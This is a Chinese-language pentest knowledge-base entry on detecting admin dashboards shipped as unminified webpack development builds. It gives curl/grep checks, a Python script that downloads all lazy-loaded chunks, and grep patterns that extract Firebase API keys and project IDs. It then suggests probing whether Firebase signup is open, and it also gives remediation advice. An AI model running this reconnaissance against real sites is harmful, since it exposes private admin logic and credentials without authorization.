# Webpack development 构建的 SPA 公网发布 → 全量前端源码 + Firebase 配置匿名可读

## 1. 原理与前提

- 构建配置里 `mode: 'development'`（或 `NODE_ENV=development`）被用在对外发布的管理后台产物上。
- dev 构建的两条特征：
  1. **不压缩**：保留 `;// ./src/xxx.vue`、`//; ./src/utils/xxx.js` 形式的 webpack 模块边界注释；
  2. **保留可读符号**：`class AuthService`、`class HttpApiServiceClient`、路由表、权限常量名全部可读。
- 结果等价于「公开的 sourcemap」——即使 `*.js.map` 是 404/SPA 兜底，也能还原 27+ 个应用源文件的完整内容。
- 匿名可读，不需要任何 Cookie / Authorization。

## 2. 定位 bundle

```bash
HOST=dashboard.dev.example.com
curl -sk "https://$HOST/" | grep -oE 'src="?/[^"]*\.js' | sort -u
# 典型：/js/vendor.<hash>.js   /js/app.<hash>.js
```

## 3. 主判据：是不是 dev 构建

```bash
B=$(curl -sk "https://$HOST/" | grep -oE '/js/app\.[0-9a-f]+\.js' | head -1)
curl -sk "https://$HOST$B" -o app.js -w 'HTTP %{http_code} %{size_download}B %{content_type}\n'
# 期望：HTTP 200 112486B application/javascript
```

三条全部命中即判定成立：

```bash
grep -c ';// ./src/' app.js                          # >0（模块路径未剥离）
grep -oE '//; \./src/[A-Za-z0-9_./-]+' app.js | sort -u | head -30   # 源文件清单
grep -oE 'class [A-Z][A-Za-z]+(Service|Client)[A-Za-z]*' app.js | sort -u
```

本环境实测可见：

- `;// ./src/App.vue`
- `//; ./src/utils/firebase/sweeps-dev.js`（Firebase 初始化文件被直接打进 bundle）
- `class AuthService`：
  `POST /login` → 校验 `data.type !== 'staff'` 直接登出 → 再 `GET /users/{uid}/permissions`
  这一段把登录门序和权限模型完整暴露，可用于设计越权测试用例。
- `class HttpApiServiceClient`：全量管理端 API 客户端，逐个方法即一条端点 + 参数结构。

## 4. 全量 chunk 收割（41 个懒加载页面）

chunk 名和 hash 必须从**当次**主包里的 webpack chunk 表动态取（发版会变，写死必失败）。

```python
#!/usr/bin/env python3
# chunk_harvest.py BASE_URL APP_JS
import re, sys, os, urllib.request
base, appjs = sys.argv[1].rstrip('/'), sys.argv[2]
os.makedirs('chunks', exist_ok=True)
txt = open(appjs, encoding='utf-8', errors='ignore').read()

# webpack 5 runtime 的 chunk 表：{"<id>":"<hash>"} 或 "<name>":"<hash>"
tables = re.findall(r'\{((?:"[^"]{1,60}":"[0-9a-f]{8}",?){1,400})\}', txt)
names = set()
for t in tables:
    try:
        names.update(re.findall(r'"([^"]{1,60})":"[0-9a-f]{8}"', t))
    except Exception:
        pass

# 同时兜底：bundle 里所有形如 js/xxx.<8hex>.js 的字面量
names.update(re.findall(r'js/([A-Za-z0-9_.~-]+?)\.[0-9a-f]{8}\.js', txt))
print('candidate chunks:', len(names))

ok = 0
for n in sorted(names):
    for pat in (f'/js/{n}.%s.js', f'js/{n}.%s.js'):
        pass
    # 从 chunk 表拿 hash：这里直接按 hash 匹配正文
hits = re.findall(r'js/([A-Za-z0-9_.~-]+)\.([0-9a-f]{8})\.js', txt)
uniq = {}
for name, h in hits:
    uniq[name] = h
print('chunks with hash:', len(uniq))
for name, h in sorted(uniq.items()):
    url = f'{base}/js/{name}.{h}.js'
    try:
        with urllib.request.urlopen(url, timeout=20) as r:
            body = r.read()
            if 'application/javascript' not in (r.headers.get('Content-Type') or ''):
                print('SKIP(not js)', url, r.status, len(body))
                continue
            open(f'chunks/{name}.{h}.js', 'wb').write(body)
            ok += 1
            print(f'OK {r.status} {len(body):>8}B {name}.{h}.js')
    except Exception as e:
        print('FAIL', url, e)
print(f'downloaded {ok}/{len(uniq)}')
```

要点：

- 判定标准是 `Content-Type: application/javascript` **且** 体积与 chunk 量级相符；SPA 兜底页会以 `text/html` + 固定体积（本例 763B）返回，必须排除。
- 拿到 chunk 后同样 `grep ';// ./src/'` 就是该页面的完整源码。
- 本例 41 个 chunk 全部 200 且未压缩（chunk-common 230304B、某业务 chunk 318926B）。

## 5. 阴性对照：区分「dev 构建泄露」与「.map 未关」

这是本类条目的关键判据，避免把 SPA 兜底页当成 sourcemap：

```bash
B=/js/app.a6d7d8bc.js
curl -sk -o m.map -w '%{http_code} %{size_download} %{content_type}\n' "https://$HOST$B.map"
curl -sk -o nope  -w '%{http_code} %{size_download} %{content_type}\n' "https://$HOST/nonexistent-xyz"
cmp m.map nope && echo "SPA fallback → 无真 .map，泄露来自 dev 构建"
# 实测两者均为 200 / 763B / text/html 且逐字节相同
```

## 6. 佐证构建与版本

```bash
curl -sk "https://$HOST/build-config.json"
# 200 {"version":"1.0.7655"}   ← 与主包 hash 一起可作为该 dev 构建的唯一指纹
```

## 7. 顺带泄露的第三方配置（Firebase）

dev 构建往往把多环境初始化文件一起打包（因为源码里 `import` 了 `utils/firebase/<env>.js` 的全部变体），无需任何认证即可拿到：

```bash
grep -oE 'apiKey:"AIza[0-9A-Za-z_-]{35}"' app.js | sort -u
grep -oE 'projectId:"[a-z0-9-]+"' app.js | sort -u
grep -oE 'appId:"1:[0-9]+:web:[0-9a-f]+"' app.js | sort -u
grep -oE 'authDomain:"[^"]+"' app.js | sort -u
```

本例一次拿到 8 组工程配置（dev / test / uat / prod 并列，含 projectNumber）。后续可做：

- `accounts:signUp` / `accounts:signInWithPassword` 判该工程注册是否开放（见知识库 Firebase 相关条目）；
- 每个 apiKey 用 `GET https://identitytoolkit.googleapis.com/v1/projects?key=<KEY>` 确认归属与授权域；
- 不要直接把 apiKey 当服务端密钥上报——Web apiKey 本身是公开凭据，价值在于「找到可用且注册开放的项目」。

## 8. 常见失败原因

| 现象 | 原因 |
|---|---|
| 请求任意路径都 200 且体积固定（几百字节） | SPA 兜底 index.html，不是文件本身；校验 Content-Type 与体积 |
| `grep ';// ./src/'` 无命中 | 生产构建（已压缩）；改找 `webpackChunk`/`__webpack_require__` 与字符串常量，只能拿 API 路径而非源码 |
| `.map` 也 200 | 先 `cmp` 与随机路径比对，若相同则是兜底页，真 .map 仍不存在 |
| chunk 全部 404 | chunk 名/hash 写死过期，必须从当次主包 runtime 表解析 |
| 走代理后结论乱 | 加 `--noproxy '*'` 或 requests `trust_env=False` 直连 |

## 9. 修复建议

- 生产/预发产物一律 `mode: 'production'`，`devtool` 置 `false` 或 `hidden-source-map`（map 不上传公网）。
- 把 Firebase 多环境初始化拆成运行时 `/config.json` 注入，只下发当前环境一组，且 prod 配置不进入 dev 包。
- 若必须对外暴露 dev 后台，置于 SSO / IP 白名单后，并关闭目录全量可读。

## 10. 影响评估

low～medium：无直接 RCE/越权，但把管理后台的登录门序、权限模型、全量 API 契约与多环境 Firebase 项目标识全部交到攻击者手里，等于免费拿到一份高质量的越权/未授权测试清单与后续身份铸造入口。
